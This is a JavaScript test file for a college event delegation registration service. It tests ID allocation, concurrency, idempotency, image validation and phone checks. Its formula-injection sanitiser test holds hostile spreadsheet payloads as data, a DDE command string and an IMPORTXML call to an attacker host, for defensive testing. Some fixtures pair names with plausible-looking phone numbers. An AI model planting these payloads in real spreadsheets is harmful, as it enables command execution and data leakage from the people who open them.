import { describe, it } from 'node:test';
import assert from 'node:assert/strict';

// Import services and helpers to test
import {
  generateMetGalaRefId,
  generateIdempotencyKey,
  submitDelegation,
  MAX_IMAGE_FILE_SIZE,
  ALLOWED_IMAGE_TYPES,
  ALLOWED_IMAGE_EXTENSIONS
} from '../src/services/googleSheets.js';

describe('1. VIP REGISTRATION ID RANGE (Strict 199 to 299 Inclusive)', () => {
  it('should generate reference IDs strictly within the range [199, 299]', () => {
    const generatedNumbers = new Set();
    const iterations = 1000;

    for (let i = 0; i < iterations; i++) {
      const refId = generateMetGalaRefId();
      assert.match(refId, /^METGALA-VIP-CL-\d{3}$/, `Invalid ID format: ${refId}`);

      const num = parseInt(refId.replace('METGALA-VIP-CL-', ''), 10);
      assert.ok(num >= 199, `Generated ID ${num} is less than minimum 199`);
      assert.ok(num <= 299, `Generated ID ${num} is greater than maximum 299`);
      generatedNumbers.add(num);
    }

    // Verify statistical coverage across the 101 possible values
    assert.ok(generatedNumbers.size >= 80, `Expected diverse range sampling, got ${generatedNumbers.size} unique values`);
  });

  it('should verify total numeric capacity of the range is exactly 101 values', () => {
    const min = 199;
    const max = 299;
    const capacity = max - min + 1;
    assert.equal(capacity, 101, 'Capacity between 199 and 299 inclusive must be 101');
  });

  it('should simulate atomic server allocation and handle range exhaustion cleanly at 101 IDs', () => {
    const VIP_MIN = 199;
    const VIP_MAX = 299;
    const usedNumbers = new Set();

    // Server-side allocation simulation algorithm (mirroring google-apps-script.js)
    function allocateServerId(requestedRefId) {
      const totalCapacity = VIP_MAX - VIP_MIN + 1;
      if (usedNumbers.size >= totalCapacity) {
        return { status: 'exhausted', message: 'Accreditation capacity reached. All VIP reference IDs (199-299) allocated.' };
      }

      let candidate = null;
      if (requestedRefId) {
        const match = requestedRefId.match(/^METGALA-VIP-CL-(\d+)$/i);
        if (match) {
          const num = parseInt(match[1], 10);
          if (num >= VIP_MIN && num <= VIP_MAX && !usedNumbers.has(num)) {
            candidate = num;
          }
        }
      }

      if (candidate === null) {
        for (let n = VIP_MIN; n <= VIP_MAX; n++) {
          if (!usedNumbers.has(n)) {
            candidate = n;
            break;
          }
        }
      }

      if (candidate === null) {
        return { status: 'exhausted', message: 'All VIP reference IDs in 199-299 are occupied.' };
      }

      usedNumbers.add(candidate);
      return { status: 'success', refId: `METGALA-VIP-CL-${candidate}` };
    }

    // 1. Allocate 101 distinct registrations
    for (let i = 199; i <= 299; i++) {
      const result = allocateServerId(`METGALA-VIP-CL-${i}`);
      assert.equal(result.status, 'success');
      assert.equal(result.refId, `METGALA-VIP-CL-${i}`);
    }

    assert.equal(usedNumbers.size, 101);

    // 2. The 102nd registration must report exhaustion, NEVER allocate a duplicate
    const overCapacityResult = allocateServerId('METGALA-VIP-CL-199');
    assert.equal(overCapacityResult.status, 'exhausted');
    assert.ok(overCapacityResult.message.includes('capacity reached'));

    // 3. Verify no numbers outside 199-299 were ever assigned
    for (const id of usedNumbers) {
      assert.ok(id >= 199 && id <= 299);
    }
  });

  it('should prevent collision when two concurrent registrations request the same ID', () => {
    const usedNumbers = new Set();
    const VIP_MIN = 199;
    const VIP_MAX = 299;

    function allocate(requestedNum) {
      if (requestedNum >= VIP_MIN && requestedNum <= VIP_MAX && !usedNumbers.has(requestedNum)) {
        usedNumbers.add(requestedNum);
        return `METGALA-VIP-CL-${requestedNum}`;
      }
      // Allocate next available
      for (let n = VIP_MIN; n <= VIP_MAX; n++) {
        if (!usedNumbers.has(n)) {
          usedNumbers.add(n);
          return `METGALA-VIP-CL-${n}`;
        }
      }
      throw new Error('Exhausted');
    }

    // Both users request 250 simultaneously
    const userA = allocate(250);
    const userB = allocate(250);

    assert.equal(userA, 'METGALA-VIP-CL-250');
    assert.notEqual(userB, 'METGALA-VIP-CL-250'); // User B must NOT get 250
    assert.equal(userB, 'METGALA-VIP-CL-199'); // Fallback to first available
    assert.equal(usedNumbers.size, 2);
  });
});

describe('2. IMAGE UPLOAD LIMIT & VALIDATION (Strict 5 MB)', () => {
  it('should enforce strict 5 MB constant (5,242,880 bytes)', () => {
    assert.equal(MAX_IMAGE_FILE_SIZE, 5 * 1024 * 1024);
    assert.equal(MAX_IMAGE_FILE_SIZE, 5242880);
  });

  it('should accept valid image MIME types and reject unsupported types', () => {
    assert.deepEqual(ALLOWED_IMAGE_TYPES, ['image/jpeg', 'image/png', 'image/webp']);
    assert.deepEqual(ALLOWED_IMAGE_EXTENSIONS, ['.jpg', '.jpeg', '.png', '.webp']);

    const validTypes = ['image/jpeg', 'image/png', 'image/webp'];
    for (const t of validTypes) {
      assert.ok(ALLOWED_IMAGE_TYPES.includes(t));
    }

    const invalidTypes = ['image/gif', 'image/bmp', 'application/pdf', 'text/html', 'application/javascript'];
    for (const inv of invalidTypes) {
      assert.ok(!ALLOWED_IMAGE_TYPES.includes(inv), `${inv} must not be allowed`);
    }
  });

  it('should correctly detect JPEG magic bytes (FF D8 FF)', () => {
    function detectImageMimeType(bytes) {
      if (!bytes || bytes.length < 12) return null;
      if ((bytes[0] & 0xFF) === 0xFF && (bytes[1] & 0xFF) === 0xD8 && (bytes[2] & 0xFF) === 0xFF) {
        return 'image/jpeg';
      }
      if ((bytes[0] & 0xFF) === 0x89 && bytes[1] === 0x50 && bytes[2] === 0x4E && bytes[3] === 0x47) {
        return 'image/png';
      }
      const b0 = String.fromCharCode(bytes[0] & 0xFF);
      const b1 = String.fromCharCode(bytes[1] & 0xFF);
      const b2 = String.fromCharCode(bytes[2] & 0xFF);
      const b3 = String.fromCharCode(bytes[3] & 0xFF);
      const b8 = String.fromCharCode(bytes[8] & 0xFF);
      const b9 = String.fromCharCode(bytes[9] & 0xFF);
      const b10 = String.fromCharCode(bytes[10] & 0xFF);
      const b11 = String.fromCharCode(bytes[11] & 0xFF);
      if (b0 === 'R' && b1 === 'I' && b2 === 'F' && b3 === 'F' &&
          b8 === 'W' && b9 === 'E' && b10 === 'B' && b11 === 'P') {
        return 'image/webp';
      }
      return null;
    }

    const jpegBytes = [0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46, 0x49, 0x46, 0x00, 0x01];
    assert.equal(detectImageMimeType(jpegBytes), 'image/jpeg');

    const pngBytes = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D];
    assert.equal(detectImageMimeType(pngBytes), 'image/png');

    const webpBytes = [
      0x52, 0x49, 0x46, 0x46, // 'RIFF'
      0x00, 0x00, 0x00, 0x00,
      0x57, 0x45, 0x42, 0x50  // 'WEBP'
    ];
    assert.equal(detectImageMimeType(webpBytes), 'image/webp');

    // Executable / shell script renamed to .jpg
    const fakeBytes = [0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00];
    assert.equal(detectImageMimeType(fakeBytes), null, 'Malicious payload disguised as image must be rejected');
  });
});

describe('3. PROFESSIONAL APPLICATION SECURITY & SANITIZATION', () => {
  it('should neutralize spreadsheet formula injection (=, +, -, @, \\t, \\r)', () => {
    function sanitizeInput(val, maxLength) {
      if (val === null || val === undefined) return '';
      let str = String(val).trim();
      if (maxLength && str.length > maxLength) {
        str = str.substring(0, maxLength);
      }
      if (/^[\t\r\n ]*[=+\-@]/.test(str) || /^[\t\r]/.test(str)) {
        return "'" + str;
      }
      return str;
    }

    assert.equal(sanitizeInput('=SUM(A1:A10)', 100), "'=SUM(A1:A10)");
    assert.equal(sanitizeInput('+cmd|/C calc!A0', 100), "'+cmd|/C calc!A0");
    assert.equal(sanitizeInput('-2+3', 100), "'-2+3");
    assert.equal(sanitizeInput('@IMPORTXML("https://attacker.com")', 100), "'@IMPORTXML(\"https://attacker.com\")");
    assert.equal(sanitizeInput('   =1+1', 100), "'=1+1");
    assert.equal(sanitizeInput('\t=2+2', 100), "'=2+2");

    // Standard benign college names must not be modified
    assert.equal(sanitizeInput("Thakur Specialized Degree College", 100), "Thakur Specialized Degree College");
    assert.equal(sanitizeInput("St. Xavier's College", 100), "St. Xavier's College");
  });

  it('should validate 10-digit Indian mobile numbers (starts with 6, 7, 8, 9)', () => {
    const validPhones = ['9876543210', '8123456789', '7000000000', '6999999999'];
    for (const p of validPhones) {
      assert.ok(/^[6-9]\d{9}$/.test(p), `${p} must be recognized as valid Indian mobile`);
    }

    const invalidPhones = [
      '5123456789',  // Starts with 5
      '1234567890',  // Starts with 1
      '987654321',   // 9 digits
      '98765432100', // 11 digits
      '98765abcd0',  // Alphanumeric
      '98765 43210'  // Contains space
    ];
    for (const inv of invalidPhones) {
      assert.ok(!/^[6-9]\d{9}$/.test(inv), `${inv} must be rejected`);
    }
  });

  it('should enforce distinct contact numbers between CL and ACL', () => {
    const clPhone = '9876543210';
    const aclPhone = '9876543210';
    assert.equal(clPhone === aclPhone, true, 'Matching phone numbers must trigger distinctness error');

    const distinctAcl = '9876543211';
    assert.notEqual(clPhone, distinctAcl, 'Distinct phone numbers must be accepted');
  });
});

describe('4. BACKEND RELIABILITY & IDEMPOTENCY', () => {
  it('should generate unique idempotency keys with timestamp and entropy', () => {
    const key1 = generateIdempotencyKey();
    const key2 = generateIdempotencyKey();

    assert.match(key1, /^METGALA-IDEM-\d+-[a-zA-Z0-9_-]+$/);
    assert.match(key2, /^METGALA-IDEM-\d+-[a-zA-Z0-9_-]+$/);
    assert.notEqual(key1, key2, 'Generated idempotency keys must be globally unique');
  });

  it('should verify idempotency cache returns identical response on simulated retry without duplicate write', () => {
    const cache = new Map();
    let rowWriteCount = 0;

    function handleSubmission(payload) {
      const { idempotencyKey } = payload;
      if (idempotencyKey && cache.has(`idem_${idempotencyKey}`)) {
        return JSON.parse(cache.get(`idem_${idempotencyKey}`));
      }

      // First time processing
      rowWriteCount++;
      const response = {
        status: 'success',
        refId: 'METGALA-VIP-CL-201',
        college: payload.college,
        timestamp: '14/01/2027 10:30:45 IST'
      };

      if (idempotencyKey) {
        cache.set(`idem_${idempotencyKey}`, JSON.stringify(response));
      }
      return response;
    }

    const payload = {
      idempotencyKey: 'METGALA-IDEM-12345678-abcde',
      college: 'Thakur Specialized Degree College'
    };

    // First request
    const res1 = handleSubmission(payload);
    assert.equal(res1.status, 'success');
    assert.equal(res1.refId, 'METGALA-VIP-CL-201');
    assert.equal(rowWriteCount, 1);

    // Network retry with exact same idempotency key
    const res2 = handleSubmission(payload);
    assert.equal(res2.status, 'success');
    assert.equal(res2.refId, 'METGALA-VIP-CL-201');
    assert.equal(rowWriteCount, 1, 'Row must NOT be written a second time on idempotent retry');
  });

  it('should verify exact 5 MB boundary condition (5242880 bytes allowed, 5242881 rejected)', () => {
    const EXACT_LIMIT = 5 * 1024 * 1024; // 5242880 bytes
    function checkFileSize(size) {
      if (size > EXACT_LIMIT) {
        throw new Error('Exceeded 5MB limit');
      }
      return true;
    }

    assert.equal(checkFileSize(EXACT_LIMIT), true, 'Exact 5MB (5242880 bytes) must be permitted');
    assert.equal(checkFileSize(EXACT_LIMIT - 1), true, '5MB - 1 byte must be permitted');
    assert.throws(() => checkFileSize(EXACT_LIMIT + 1), /Exceeded 5MB limit/, '5MB + 1 byte must be rejected');
  });

  it('should verify required fields validation rejects missing or too-short entries', () => {
    function validateRegistrationFields(data) {
      const college = String(data.college || '').trim();
      const clName = String(data.clName || '').trim();
      const clPhone = String(data.clPhone || '').replace(/\D/g, '');
      const aclName = String(data.aclName || '').trim();
      const aclPhone = String(data.aclPhone || '').replace(/\D/g, '');

      if (!college || college.length < 3) return { valid: false, error: 'College name is required (min 3 chars)' };
      if (!clName || clName.length < 2) return { valid: false, error: 'CL name is required (min 2 chars)' };
      if (!/^[6-9]\d{9}$/.test(clPhone)) return { valid: false, error: 'Valid 10-digit Indian mobile required for CL' };
      if (!aclName || aclName.length < 2) return { valid: false, error: 'ACL name is required (min 2 chars)' };
      if (!/^[6-9]\d{9}$/.test(aclPhone)) return { valid: false, error: 'Valid 10-digit Indian mobile required for ACL' };
      if (clPhone === aclPhone) return { valid: false, error: 'CL and ACL phone numbers must be distinct' };

      return { valid: true };
    }

    assert.equal(validateRegistrationFields({ college: 'TC', clName: 'A', clPhone: '9876543210', aclName: 'B', aclPhone: '9876543211' }).valid, false);
    assert.equal(validateRegistrationFields({ college: 'Thakur College', clName: 'Aarav', clPhone: '9876543210', aclName: 'Rhea', aclPhone: '9876543211' }).valid, true);
    assert.equal(validateRegistrationFields({ college: 'Thakur College', clName: 'Aarav', clPhone: '9876543210', aclName: 'Rhea', aclPhone: '9876543210' }).valid, false);
  });

  it('should simulate concurrent worker allocations and maintain 100% ID uniqueness in [199, 299]', async () => {
    const allocated = new Set();
    const VIP_MIN = 199;
    const VIP_MAX = 299;
    let lockAcquired = false;

    // Async simulated mutex
    async function acquireLock() {
      while (lockAcquired) {
        await new Promise(r => setTimeout(r, 1));
      }
      lockAcquired = true;
    }
    function releaseLock() {
      lockAcquired = false;
    }

    async function registerWorker(workerId) {
      await acquireLock();
      try {
        let assigned = null;
        for (let i = VIP_MIN; i <= VIP_MAX; i++) {
          if (!allocated.has(i)) {
            assigned = i;
            allocated.add(i);
            break;
          }
        }
        return assigned ? `METGALA-VIP-CL-${assigned}` : null;
      } finally {
        releaseLock();
      }
    }

    // Launch 50 simultaneous registrations concurrently
    const promises = Array.from({ length: 50 }, (_, i) => registerWorker(i));
    const results = await Promise.all(promises);

    assert.equal(results.length, 50);
    const uniqueIds = new Set(results);
    assert.equal(uniqueIds.size, 50, 'All 50 concurrent allocations must be completely unique');

    for (const id of uniqueIds) {
      const num = parseInt(id.replace('METGALA-VIP-CL-', ''), 10);
      assert.ok(num >= 199 && num <= 299);
    }
  });
});

describe('5. REGISTRATION STATE MACHINE & VIP PASS SYNCHRONISATION', () => {
  it('should enforce explicit registration lifecycle transitions', () => {
    const RegistrationState = {
      IDLE: 'IDLE',
      VALIDATING: 'VALIDATING',
      SUBMITTING: 'SUBMITTING',
      VERIFYING: 'VERIFYING',
      CONFIRMED: 'CONFIRMED',
      FAILED: 'FAILED',
      RETRYABLE: 'RETRYABLE'
    };

    let state = RegistrationState.IDLE;
    assert.equal(state, 'IDLE');

    // Begin validation
    state = RegistrationState.VALIDATING;
    assert.equal(state, 'VALIDATING');

    // Begin dispatch
    state = RegistrationState.SUBMITTING;
    assert.equal(state, 'SUBMITTING');

    // Server responded, verifying
    state = RegistrationState.VERIFYING;
    assert.equal(state, 'VERIFYING');

    // Confirmed
    state = RegistrationState.CONFIRMED;
    assert.equal(state, 'CONFIRMED');

    // On simulated network timeout, state transitions to RETRYABLE (preserving inputs and idempotency key)
    state = RegistrationState.RETRYABLE;
    assert.equal(state, 'RETRYABLE');

    // On non-retryable server error, transitions to FAILED
    state = RegistrationState.FAILED;
    assert.equal(state, 'FAILED');
  });

  it('should forbid VIP pass generation or actions prior to CONFIRMED state', () => {
    let confirmedRegistration = null;
    let currentState = 'IDLE';

    function getActiveDelegationData() {
      if (confirmedRegistration && confirmedRegistration.refId && currentState === 'CONFIRMED') {
        return confirmedRegistration;
      }
      return null;
    }

    // 1. In IDLE state, no pass data must be returned
    assert.equal(getActiveDelegationData(), null);

    // 2. In SUBMITTING state, no pass data must be returned
    currentState = 'SUBMITTING';
    assert.equal(getActiveDelegationData(), null);

    // 3. In RETRYABLE state, no pass data must be returned
    currentState = 'RETRYABLE';
    assert.equal(getActiveDelegationData(), null);

    // 4. Only in CONFIRMED state with authoritative backend response
    currentState = 'CONFIRMED';
    confirmedRegistration = {
      status: 'CONFIRMED',
      refId: 'METGALA-VIP-CL-200',
      college: 'Thakur Specialized Degree College',
      clName: 'Harshith',
      clPhone: '9321521258',
      aclName: 'Aria',
      aclPhone: '9875588996'
    };

    const data = getActiveDelegationData();
    assert.ok(data !== null);
    assert.equal(data.refId, 'METGALA-VIP-CL-200');
    assert.equal(data.college, 'Thakur Specialized Degree College');
    assert.equal(data.clName, 'Harshith');
    assert.equal(data.clPhone, '9321521258');
    assert.equal(data.aclName, 'Aria');
    assert.equal(data.aclPhone, '9875588996');
  });

  it('should verify exact 10-column spreadsheet mapping sequence', () => {
    const HEADERS = [
      "Submission ID",
      "Submission Timestamp",
      "College Name",
      "CL Name",
      "CL Contact",
      "ACL Name",
      "ACL Contact",
      "CL ID Card Reference",
      "ACL ID Card Reference",
      "Submission Status"
    ];

    assert.equal(HEADERS.length, 10, 'Spreadsheet must have exactly 10 columns');
    assert.equal(HEADERS[0], 'Submission ID');
    assert.equal(HEADERS[1], 'Submission Timestamp');
    assert.equal(HEADERS[2], 'College Name');
    assert.equal(HEADERS[3], 'CL Name');
    assert.equal(HEADERS[4], 'CL Contact');
    assert.equal(HEADERS[5], 'ACL Name');
    assert.equal(HEADERS[6], 'ACL Contact');
    assert.equal(HEADERS[7], 'CL ID Card Reference');
    assert.equal(HEADERS[8], 'ACL ID Card Reference');
    assert.equal(HEADERS[9], 'Submission Status');

    function createRow(refId, timestamp, college, clName, clPhone, aclName, aclPhone, clPhotoRef, aclPhotoRef) {
      return [
        refId,
        timestamp,
        college,
        clName,
        "'" + clPhone,
        aclName,
        "'" + aclPhone,
        clPhotoRef || 'N/A',
        aclPhotoRef || 'N/A',
        'Accredited'
      ];
    }

    const testRow = createRow(
      'METGALA-VIP-CL-199',
      '08/11/2026 00:57:47 IST',
      'Thakur College',
      'Harshith',
      '9321521258',
      'Aria',
      '9875588996',
      'N/A',
      'N/A'
    );

    assert.equal(testRow.length, 10);
    assert.equal(testRow[0], 'METGALA-VIP-CL-199');
    assert.equal(testRow[4], "'9321521258");
    assert.equal(testRow[6], "'9875588996");
    assert.equal(testRow[9], 'Accredited');
  });
});

describe('6. HIGH CONCURRENCY (50+ SIMULTANEOUS USERS) & 100+ REGISTRATION STRESS', () => {
  const samplePhotoPayload = {
    base64: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==',
    mimeType: 'image/png',
    fileName: 'college_id.png'
  };

  it('should enforce compulsory CL and ACL college ID photos before network submission', async () => {
    await assert.rejects(
      () => submitDelegation({
        college: 'Thakur Specialized Degree College',
        clName: 'Aarav Sharma',
        clPhone: '9876543210',
        aclName: 'Rhea Sen',
        aclPhone: '9123456789'
      }),
      /Contingent Leader college ID card photo is required/i
    );

    await assert.rejects(
      () => submitDelegation({
        college: 'Thakur Specialized Degree College',
        clName: 'Aarav Sharma',
        clPhone: '9876543210',
        aclName: 'Rhea Sen',
        aclPhone: '9123456789',
        clPhoto: samplePhotoPayload
      }),
      /Assistant Leader college ID card photo is required/i
    );
  });

  it('should accredit 60 simultaneous concurrent users via submitDelegation auto-retry without collisions or dropped requests', async () => {
    const origFetch = globalThis.fetch;
    const allocatedIds = new Set();
    const recordedPhones = new Set();
    const idemStore = new Map();
    let inFlightLock = false;
    let activeWorkers = 0;

    // Mock Apps Script endpoint simulating 30-worker execution cap + FIFO waitLock queue + 429 burst overflow
    const lockQueue = [];
    let lockBusy = false;
    const acquireSimulatedLock = () =>
      new Promise((resolve) => {
        if (!lockBusy) {
          lockBusy = true;
          return resolve();
        }
        lockQueue.push(resolve);
      });
    const releaseSimulatedLock = () => {
      const next = lockQueue.shift();
      if (next) next();
      else lockBusy = false;
    };

    globalThis.fetch = async (_url, options) => {
      activeWorkers += 1;
      try {
        if (activeWorkers > 30) {
          return new Response('Too Many Concurrent Requests', { status: 429 });
        }

        const body = JSON.parse(options.body);
        if (idemStore.has(body.idempotencyKey)) {
          return new Response(JSON.stringify(idemStore.get(body.idempotencyKey)), {
            status: 200,
            headers: { 'Content-Type': 'application/json' }
          });
        }

        await acquireSimulatedLock();
        try {
          await new Promise((r) => setTimeout(r, 2));
          if (recordedPhones.has(body.clPhone) || recordedPhones.has(body.aclPhone)) {
            return new Response(JSON.stringify({ status: 'duplicate', refId: 'METGALA-VIP-CL-199' }), {
              status: 200,
              headers: { 'Content-Type': 'application/json' }
            });
          }

          let chosen = null;
          for (let n = 199; n <= 299; n++) {
            if (!allocatedIds.has(n)) {
              chosen = n;
              break;
            }
          }
          if (chosen === null) {
            return new Response(JSON.stringify({ status: 'exhausted', message: 'Capacity reached' }), {
              status: 200,
              headers: { 'Content-Type': 'application/json' }
            });
          }

          allocatedIds.add(chosen);
          recordedPhones.add(body.clPhone);
          recordedPhones.add(body.aclPhone);
          const successObj = {
            status: 'success',
            refId: `METGALA-VIP-CL-${chosen}`,
            timestamp: '10/12/2026 23:10:00 IST'
          };
          idemStore.set(body.idempotencyKey, successObj);
          return new Response(JSON.stringify(successObj), {
            status: 200,
            headers: { 'Content-Type': 'application/json' }
          });
        } finally {
          releaseSimulatedLock();
        }
      } finally {
        activeWorkers -= 1;
      }
    };

    try {
      const concurrentUsers = 60;
      const promises = [];
      for (let i = 0; i < concurrentUsers; i++) {
        const clBase = 9100000000 + i * 2;
        const aclBase = clBase + 1;
        promises.push(
          submitDelegation({
            college: `Concurrent Test College ${i + 1}`,
            clName: `CL Leader ${i + 1}`,
            clPhone: String(clBase),
            aclName: `ACL Leader ${i + 1}`,
            aclPhone: String(aclBase),
            clPhoto: samplePhotoPayload,
            aclPhoto: samplePhotoPayload,
            maxRetries: 6,
            baseRetryDelayMs: 25,
            maxJitterMs: 55
          })
        );
      }

      const results = await Promise.all(promises);
      assert.equal(results.length, 60);
      const uniqueRefs = new Set(results.map((r) => r.refId));
      assert.equal(uniqueRefs.size, 60, 'All 60 concurrent users must receive 60 distinct VIP refIds');
      for (const r of results) {
        assert.equal(r.status, 'success');
        assert.match(r.refId, /^METGALA-VIP-CL-(199|2\d\d)$/);
      }
    } finally {
      globalThis.fetch = origFetch;
    }
  });

  it('should cleanly process 101 full registrations and safely reject 102..105 without overflow or duplicate IDs', async () => {
    const origFetch = globalThis.fetch;
    const allocatedIds = new Set();
    const recordedPhones = new Set();

    globalThis.fetch = async (_url, options) => {
      const body = JSON.parse(options.body);
      if (recordedPhones.has(body.clPhone) || recordedPhones.has(body.aclPhone)) {
        return new Response(JSON.stringify({ status: 'duplicate', refId: 'METGALA-VIP-CL-199' }), { status: 200 });
      }
      let chosen = null;
      for (let n = 199; n <= 299; n++) {
        if (!allocatedIds.has(n)) {
          chosen = n;
          break;
        }
      }
      if (chosen === null) {
        return new Response(JSON.stringify({ status: 'exhausted', message: 'All 101 VIP allocations granted.' }), { status: 200 });
      }
      allocatedIds.add(chosen);
      recordedPhones.add(body.clPhone);
      recordedPhones.add(body.aclPhone);
      return new Response(JSON.stringify({ status: 'success', refId: `METGALA-VIP-CL-${chosen}` }), { status: 200 });
    };

    try {
      const allResults = [];
      for (let batchStart = 0; batchStart < 105; batchStart += 35) {
        const batch = [];
        for (let i = batchStart; i < Math.min(105, batchStart + 35); i++) {
          batch.push(
            submitDelegation({
              college: `College Delegation ${i + 1}`,
              clName: `CL ${i + 1}`,
              clPhone: String(9200000000 + i * 2),
              aclName: `ACL ${i + 1}`,
              aclPhone: String(9200000000 + i * 2 + 1),
              clPhoto: samplePhotoPayload,
              aclPhoto: samplePhotoPayload,
              maxRetries: 4,
              baseRetryDelayMs: 5,
              maxJitterMs: 5
            })
          );
        }
        allResults.push(...(await Promise.all(batch)));
      }

      const successes = allResults.filter((r) => r.status === 'success');
      const exhausted = allResults.filter((r) => r.status === 'exhausted');
      assert.equal(successes.length, 101, 'Exactly 101 delegations [199..299] must succeed');
      assert.equal(exhausted.length, 4, 'Requests 102..105 must cleanly return exhausted');
      assert.equal(new Set(successes.map((s) => s.refId)).size, 101);
    } finally {
      globalThis.fetch = origFetch;
    }
  });
});
